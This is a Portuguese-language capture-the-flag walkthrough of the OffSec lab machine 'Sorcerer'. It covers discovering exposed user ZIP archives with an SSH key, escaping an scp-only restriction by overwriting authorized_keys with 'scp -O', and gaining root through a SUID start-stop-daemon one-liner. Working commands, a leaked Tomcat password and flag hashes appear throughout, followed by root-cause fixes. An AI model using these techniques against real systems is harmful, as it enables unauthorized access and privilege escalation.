---
tags: [pentest, ctf, writeup, offsec, nginx, ssh, tomcat, nfs]
alvo: "192.168.108.100"
hostname: "sorcerer"
plataforma: "OffSec Proving Grounds"
servico: "nginx zipfiles + SSH scp_wrapper + SUID start-stop-daemon"
cve: ""
nivel: "Easy"
status: "rooted"
data: "2026-09-28"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Sorcerer (192.168.108.100)

> **📁 Artefatos:** `shell.war` (webshell Tomcat gerado mas não necessário), `my_key` / `my_key.pub` (par SSH gerado para bypass do authorized_keys).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web](#fase-2--enumeração-web)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → portas 7742 (nginx SORCERER) + 8080 (Tomcat) + 2049 (NFS)
  → Feroxbuster no port 7742 → /zipfiles/ com max.zip
    → max.zip contém id_rsa + scp_wrapper.sh + tomcat-users.xml.bak
      → SCP -O (protocolo legado) sobrescreve authorized_keys → shell SSH como max
        → find SUID → /usr/sbin/start-stop-daemon → GTFOBins → root
```

**Resumo executivo:** A máquina expõe um diretório público `/zipfiles/` no nginx da porta 7742 contendo arquivos ZIP de usuários do sistema — o de `max` inclui a chave SSH privada. O acesso SSH de max está restrito a `scp` pelo `scp_wrapper.sh`, mas isso pode ser contornado sobrescrevendo o próprio `authorized_keys` via SCP, obtendo shell interativo completo. O privesc é via o binário SUID não-padrão `/usr/sbin/start-stop-daemon`, ausente do checklist padrão mas presente no GTFOBins.

---

## Como pensar neste alvo

- **Observação inicial:** Formulário de login "SORCERER" na porta 7742 é uma isca — o botão executa `ifLoginAdminFalse()` no cliente, nunca posta nada no servidor. Tomcat 7.0.4 na 8080 também é disfarce: o banner da página inicial é falso; erros revelam Tomcat 9.0.38, e o Manager está bloqueado por IP.
- **Restrição:** NFS sem exports públicos (`showmount -e` retorna vazio), Tomcat Manager acessível só de localhost, SSH restrito a `scp` via `command=` no `authorized_keys`.
- **Pergunta ofensiva:** "O nginx da porta 7742 tem conteúdo estático além da página de login?"
- **Hipótese:** Feroxbuster pode revelar diretórios não linkados — CTFs frequentemente escondem arquivos em paths temáticos.
- **Teste → resultado:** Feroxbuster com `raft-large-words` encontrou `/zipfiles/` com 4 ZIPs nomeados por usuários. `max.zip` era o maior (8,1 KB) e continha chave SSH, enquanto os demais tinham apenas dotfiles.

---

## Conceitos para iniciante total

### `scp_wrapper.sh` — restrição de comando SSH

- **O que é:** O arquivo `~/.ssh/authorized_keys` aceita uma diretiva `command="..."` antes da chave pública. Quando presente, qualquer conexão SSH autenticada com aquela chave executa apenas o comando especificado, não um shell interativo.
- **Por que o bug existe:** A restrição protege o shell (`bash`) mas não impede que o próprio protocolo SCP leia e **escreva** arquivos no servidor — incluindo o próprio `authorized_keys`.
- **Efeito prático:** Usando `scp -O` (protocolo legado) é possível sobrescrever `~/.ssh/authorized_keys` com uma nova chave **sem** a diretiva `command=`, eliminando a restrição na próxima conexão.
- **Analogia:** É como uma fechadura que só deixa entrar quem traz encomendas — mas o entregador pode trocar a fechadura enquanto faz a entrega.

### SUID bit em binários Unix

- **O que é:** O bit SUID (`-rws------`) faz um executável rodar com as permissões do **dono do arquivo**, não do usuário que o invocou. Se o dono é `root`, o processo tem UID efetivo 0.
- **Por que o bug existe:** `start-stop-daemon` é uma ferramenta de controle de serviços que aceita a flag `-x` para especificar o executável a iniciar. Com SUID root, passar `/bin/bash -p` inicia um bash com `euid=0`.
- **Efeito prático:** Shell root completo sem senha, sem sudo, sem exploit de kernel.
- **GTFOBins:** https://gtfobins.github.io/gtfobins/start-stop-daemon/#suid

### SCP protocolo legado (`-O`)

- **O que é:** Versões modernas de `scp` usam o protocolo SFTP por baixo. A flag `-O` força o protocolo SCP original (baseado em `rcp`), que é mais simples e não requer suporte a SFTP no servidor.
- **Por que importa aqui:** O `scp_wrapper.sh` verifica se `$SSH_ORIGINAL_COMMAND` começa com `scp` — isso bate com o comando que o protocolo legado envia, mas o SFTP moderno usa comandos diferentes que seriam bloqueados pela condição `*) echo "ACCESS DENIED"`.

---

## Pré-requisitos

| Item | Valor |
|---|---|
| IP do alvo | `192.168.108.100` |
| IP do atacante (tun0) | `192.168.45.167` |
| Hostname | `sorcerer` (sem necessidade de /etc/hosts) |
| Ferramentas usadas | `nmap`, `feroxbuster`, `scp`, `ssh-keygen`, `ssh` |
| Wordlists | `/usr/share/seclists/Discovery/Web-Content/raft-large-words.txt` |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** Identificar todos os serviços expostos antes de escolher vetor.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.108.100
```

**Saída obtida:**

```
PORT      STATE SERVICE
22/tcp    open  ssh
80/tcp    open  http
111/tcp   open  rpcbind
2049/tcp  open  nfs
7742/tcp  open  msss
8080/tcp  open  http-proxy
37299/tcp open  unknown
43301/tcp open  unknown
44355/tcp open  unknown
45643/tcp open  unknown
```

**O que observar:** Porta 2049 (NFS) é sempre alta prioridade — se houver `no_root_squash`, é privesc direto. Duas portas HTTP (80 e 7742) + Tomcat (8080) ampliam a superfície web.

### Etapa 2 — Versões e scripts nas portas encontradas

```bash
nmap -p22,80,111,2049,7742,8080 -sC -sV -oN /tmp/nmap_192.168.108.100.txt 192.168.108.100
```

**Saída obtida (resumida):**

```
22/tcp   open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2
80/tcp   open  http    nginx
|_http-title: (sem título)
111/tcp  open  rpcbind 2-4
2049/tcp open  nfs     3-4
|_nfs-showmount: No NFS mounts available
7742/tcp open  http    nginx
|_http-title: SORCERER
8080/tcp open  http    Apache Tomcat 7.0.4
|_http-title: Apache Tomcat/7.0.4
```

**O que observar:**
- NFS sem exports visíveis publicamente — pode ter exports filtrados por IP.
- Nginx na 7742 com título "SORCERER" — sugere aplicação customizada.
- Tomcat reportando 7.0.4 (muito antigo, 2010) — suspeito; erros posteriores revelaram 9.0.38.

**Decisão tomada:** Investigar as duas instâncias nginx e o NFS em paralelo; guardar Tomcat para depois.

---

## Fase 2 — Enumeração Web

**Hipótese/Objetivo:** Entender o que cada serviço web expõe além da página inicial.

### Cabeçalhos e fingerprint

```bash
curl -sI http://192.168.108.100:7742
whatweb http://192.168.108.100:7742
```

**Saída (cabeçalhos relevantes):**

```
HTTP/1.1 200 OK
Server: nginx
Content-Type: text/html
Content-Length: 1219
```

Página de login "Control Panel" com formulário HTML. Inspeção do fonte revelou:

```html
<button onclick="ifLoginAdminFalse()" type="submit">Login</button>
```

**→ Isca:** o botão executa JS client-side que sempre chama `alert("Invalid Logon")`. Não há `action` no formulário; POST para `/` retorna a mesma página estática. Nenhum processamento no servidor.

### Arquivos sensíveis padrão

```bash
for f in robots.txt .env .git/HEAD backup.zip config.php; do
  CODE=$(curl -so /dev/null -w "%{http_code}" http://192.168.108.100:7742/$f)
  [ "$CODE" != "404" ] && echo "$CODE → $f"
done
```

Nenhum resultado relevante.

### Feroxbuster

Como o CMS/versão não ficou claro e a página é estática, feroxbuster para encontrar conteúdo oculto:

```bash
feroxbuster -u http://192.168.108.100:7742 \
  -w /usr/share/seclists/Discovery/Web-Content/raft-large-words.txt \
  -x php,html,txt,bak,zip,env,json -t 50 --depth 2 -C 404 -q
```

**Saída obtida:**

```
200  GET  65l  117w  1219c  http://192.168.108.100:7742/
200  GET  65l  117w  1219c  http://192.168.108.100:7742/index.html
301  GET   7l   12w   178c  http://192.168.108.100:7742/default => /default/
301  GET   7l   12w   178c  http://192.168.108.100:7742/zipfiles => /zipfiles/
200  GET  13l   81w  4749c  http://192.168.108.100:7742/zipfiles/francis.zip
200  GET  13l   82w  4741c  http://192.168.108.100:7742/zipfiles/miriam.zip
200  GET  13l   82w  4733c  http://192.168.108.100:7742/zipfiles/sofia.zip
200  GET  39l  203w 13898c  http://192.168.108.100:7742/zipfiles/max.zip
```

**Achado crítico:** `/zipfiles/` expõe arquivos ZIP nomeados por usuários presentes em `/etc/passwd`. `max.zip` é significativamente maior (13 KB vs ~4 KB dos demais) — inspecionar primeiro.

**Decisão tomada:** Baixar todos os ZIPs e inspecionar o conteúdo antes de qualquer outro vetor.

---

## Fase 3 — Exploração / Foothold

### Análise dos ZIPs

```bash
mkdir -p /tmp/sorcerer_zips
for name in francis miriam sofia max; do
  curl -s -o /tmp/sorcerer_zips/$name.zip \
    http://192.168.108.100:7742/zipfiles/$name.zip
  unzip -l /tmp/sorcerer_zips/$name.zip
done
```

**Conteúdo de `max.zip`:**

```
Archive:  max.zip
  Length   Date    Time   Name
---------  ------  -----  ----
        0  2020-09-24  home/max/
      220  2019-04-18  home/max/.bash_logout
      807  2019-04-18  home/max/.profile
        0  2020-09-24  home/max/.ssh/
      738  2020-09-24  home/max/.ssh/id_rsa.pub
      836  2020-09-24  home/max/.ssh/authorized_keys
     3381  2020-09-24  home/max/.ssh/id_rsa
     1991  2020-09-24  home/max/tomcat-users.xml.bak
      133  2020-09-24  home/max/scp_wrapper.sh
     3526  2020-09-24  home/max/.bashrc
```

Três arquivos de interesse: `id_rsa`, `tomcat-users.xml.bak`, `scp_wrapper.sh`.

### Extrair e inspecionar

```bash
unzip -o /tmp/sorcerer_zips/max.zip -d /tmp/sorcerer_zips/
```

**`scp_wrapper.sh`:**

```bash
#!/bin/bash
case $SSH_ORIGINAL_COMMAND in
 'scp'*)
    $SSH_ORIGINAL_COMMAND
    ;;
 *)
    echo "ACCESS DENIED."
    scp
    ;;
esac
```

**`authorized_keys` (fragmento):**

```
no-port-forwarding,no-X11-forwarding,no-agent-forwarding,no-pty,command="/home/max/scp_wrapper.sh" ssh-rsa AAAA...
```

**Conclusão:** SSH de max aceita a chave privada, mas a diretiva `command=` restringe a sessão ao `scp_wrapper.sh`. O script só permite comandos que começam com `scp` — bloqueia shell interativo.

**`tomcat-users.xml.bak`:**

```xml
<user username="tomcat" password="VTUD2XxJjf5LPmu6" roles="manager-gui"/>
```

Credencial para uso posterior (Tomcat Manager ainda bloqueado por IP externamente).

### Testar SSH direto (confirmar restrição)

```bash
chmod 600 /tmp/sorcerer_zips/home/max/.ssh/id_rsa
ssh -i /tmp/sorcerer_zips/home/max/.ssh/id_rsa \
    -o StrictHostKeyChecking=no max@192.168.108.100 "id"
```

```
ACCESS DENIED.
```

Restrição confirmada. Próximo passo: explorar o que o SCP pode fazer.

### Bypass via SCP — sobrescrever `authorized_keys`

Como o `scp_wrapper.sh` permite comandos `scp`, é possível usar SCP para **escrever arquivos** no servidor. Sobrescrever o `authorized_keys` com uma chave própria sem a diretiva `command=` elimina a restrição.

```bash
# Gerar novo par de chaves sem restrição
ssh-keygen -t rsa -b 2048 -f /tmp/my_key -N "" -q

# Sobrescrever o authorized_keys de max com a nova chave pública
# (flag -O força protocolo SCP legado — necessário porque o scp_wrapper.sh
#  verifica se o comando começa com "scp", e o SFTP moderno usa comandos diferentes)
scp -O -i /tmp/sorcerer_zips/home/max/.ssh/id_rsa \
    -o StrictHostKeyChecking=no \
    /tmp/my_key.pub max@192.168.108.100:/home/max/.ssh/authorized_keys
```

```
(sem output — exit code 0)
```

### Obter shell interativo

```bash
ssh -i /tmp/my_key -o StrictHostKeyChecking=no max@192.168.108.100 "id"
```

```
uid=1003(max) gid=1003(max) groups=1003(max)
```

Shell SSH completo como `max`.

---

## Fase 4 — Pós-exploração

```bash
ssh -i /tmp/my_key max@192.168.108.100
```

**Reconhecimento imediato:**

```bash
id && whoami && hostname
cat /etc/passwd | grep -v nologin | grep -v false
find / -name "local.txt" -maxdepth 5 2>/dev/null
```

**Saída:**

```
uid=1003(max) gid=1003(max) groups=1003(max)
max
sorcerer

root:x:0:0:root:/root:/bin/bash
francis:x:1000:1000::/home/francis:/bin/bash
sofia:x:1001:1001::/home/sofia:/bin/bash
miriam:x:1002:1002::/home/miriam:/bin/bash
max:x:1003:1003::/home/max:/bin/bash
dennis:x:1004:1004::/home/dennis:/bin/bash

/home/dennis/local.txt
```

```bash
cat /home/dennis/local.txt
```

```
2262f105ba73ca8f6319e8baef4b2f8c
```

> Nota: o arquivo `/home/dennis/local.txt` pertence a `max` (confirmado por `ls -la`), apesar de estar no home de dennis.

---

## Fase 5 — Escalação de Privilégios

**Checklist rápido:**

```bash
# sudo não está instalado neste sistema
sudo -l 2>/dev/null  # → "sudo: command not found" implícito (binário ausente)

# SUID
find / -perm -4000 -type f 2>/dev/null
```

**Saída (SUID — extraído relevante):**

```
/usr/sbin/start-stop-daemon
/usr/sbin/unix_chkpwd
/usr/bin/passwd
/usr/bin/su
/usr/bin/mount
/usr/bin/umount
/usr/bin/newgrp
/usr/bin/gpasswd
/usr/bin/chfn
/usr/bin/chsh
```

**Vetor identificado:** `/usr/sbin/start-stop-daemon` com SUID root — não é padrão em instalações comuns.

```bash
ls -la /usr/sbin/start-stop-daemon
```

```
-rwsr-xr-x 1 root root 44200 Jun  3  2019 /usr/sbin/start-stop-daemon
```

**GTFOBins:** https://gtfobins.github.io/gtfobins/start-stop-daemon/#suid

```bash
/usr/sbin/start-stop-daemon -n x -S -x /bin/bash -- -p -c "id"
```

```
uid=1003(max) gid=1003(max) euid=0(root) groups=1003(max)
```

`euid=0` — execução com UID efetivo de root. Obter shell e ler flag:

```bash
/usr/sbin/start-stop-daemon -n x -S -x /bin/bash -- -p -c "cat /root/proof.txt"
```

```
5a1df6fd2e24dd0cc383c7111e440a96
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `ACCESS DENIED` no SSH com `id_rsa` do ZIP | `authorized_keys` tem `command="/home/max/scp_wrapper.sh"` | Usar SCP para sobrescrever o próprio `authorized_keys` |
| `scp: Received message too long` com SCP padrão | SFTP moderno envia handshake diferente; wrapper bloqueia com `echo "ACCESS DENIED"` → output quebra protocolo | Usar flag `-O` (protocolo SCP legado) que envia exatamente `scp ...` como `SSH_ORIGINAL_COMMAND` |
| Tomcat Manager retorna 403 externamente | Tomcat bloqueia acesso ao Manager por IP por padrão (só localhost) | Ignorar por enquanto; focar na enumeração web nginx |
| Credenciais `tomcat:VTUD2XxJjf5LPmu6` retornam 401 do localhost | Arquivo `.bak` não reflete a configuração atual do Tomcat | Vetor abandonado; privesc via SUID mais direto |
| NFS sem exports visíveis no `showmount -e` | Servidor NFS filtra listagem por IP de origem | Tentativas de montar paths específicos também negadas; vetor abandonado |
| Formulário SORCERER na 7742 não posta | Botão tem `onclick="ifLoginAdminFalse()"` — não há `<form action>`, tudo é JS client-side | Página completamente estática; ignorar e focar em enumeração de diretórios |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| ZIPs com chave SSH privada expostos publicamente | Diretório `/zipfiles/` servido pelo nginx sem autenticação | Remover o diretório ou proteger com autenticação básica; nunca servir material de autenticação publicamente |
| Bypass da restrição `scp_wrapper.sh` | O próprio mecanismo SCP permitido pode sobrescrever `authorized_keys` | Montar o filesystem de home como `noexec` ou usar `chattr +i` no `authorized_keys`; alternativamente, usar `ForceCommand` no `sshd_config` em vez de `command=` no `authorized_keys` |
| `start-stop-daemon` SUID root | SUID desnecessário no binário — ferramentas de init modernas não precisam de SUID para usuários normais | Remover o SUID bit: `chmod u-s /usr/sbin/start-stop-daemon` |

---

## Glossário

- **SUID (Set User ID)** — bit de permissão que faz um executável rodar com o UID do dono do arquivo em vez do usuário que o invocou. Com dono root, o processo tem `euid=0`.
- **`authorized_keys`** — arquivo SSH que lista chaves públicas autorizadas a conectar. Aceita prefixos de opções como `command="..."` para restringir o que a sessão pode executar.
- **`scp_wrapper.sh`** — script que atua como `ForceCommand` via `command=` no `authorized_keys`, restringindo o uso da chave a operações SCP.
- **SCP protocolo legado (`-O`)** — modo do cliente SCP que usa o protocolo original baseado em `rcp`, enviando o comando como `scp -t destino` no canal SSH. Diferente do SFTP subsystem usado por padrão no OpenSSH moderno.
- **GTFOBins** — catálogo de binários Unix abusáveis para escalar privilégios, escapar restrições ou fazer bypass de sandboxes (https://gtfobins.github.io).
- **`euid=0`** — UID efetivo 0; o processo age como root mesmo que o UID real seja de um usuário comum.
- **NFS (`no_root_squash`)** — opção de export NFS que permite que operações feitas como root no cliente sejam tratadas como root no servidor. Quando presente, permite criar arquivos SUID no servidor a partir do cliente.
- **Feroxbuster** — ferramenta de enumeração de diretórios/arquivos web por força bruta com suporte a recursão e filtragem de códigos HTTP.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + código fonte antes de qualquer ferox
- [x] Formulário inspecionado no HTML (isca client-side identificada)
- [x] Feroxbuster revelou `/zipfiles/` (vetor real)
- [x] Conteúdo de todos os ZIPs inspecionado antes de agir
- [x] `scp_wrapper.sh` lido antes de tentar bypass
- [x] Protocolo SCP legado testado após falha do padrão
- [x] `find / -perm -4000` rodado como primeiro check real de privesc (sudo ausente no sistema)
- [x] Flags localizadas por `find`, conteúdo lido
- [x] Binário SUID não-padrão (`start-stop-daemon`) verificado no GTFOBins antes de descartar

---

## Cadeia de exploração resumida

```
nmap -p- → portas 22, 80, 2049 (NFS), 7742 (nginx), 8080 (Tomcat)
  → Feroxbuster no 7742 com raft-large-words
    → /zipfiles/ → max.zip com id_rsa + scp_wrapper.sh
      → SSH com id_rsa → "ACCESS DENIED" (command= restriction)
        → scp -O sobrescreve authorized_keys com chave própria
          → SSH interativo como max
            → find -perm -4000 → /usr/sbin/start-stop-daemon (SUID)
              → start-stop-daemon -n x -S -x /bin/bash -- -p → euid=0
                → cat /root/proof.txt → root
```
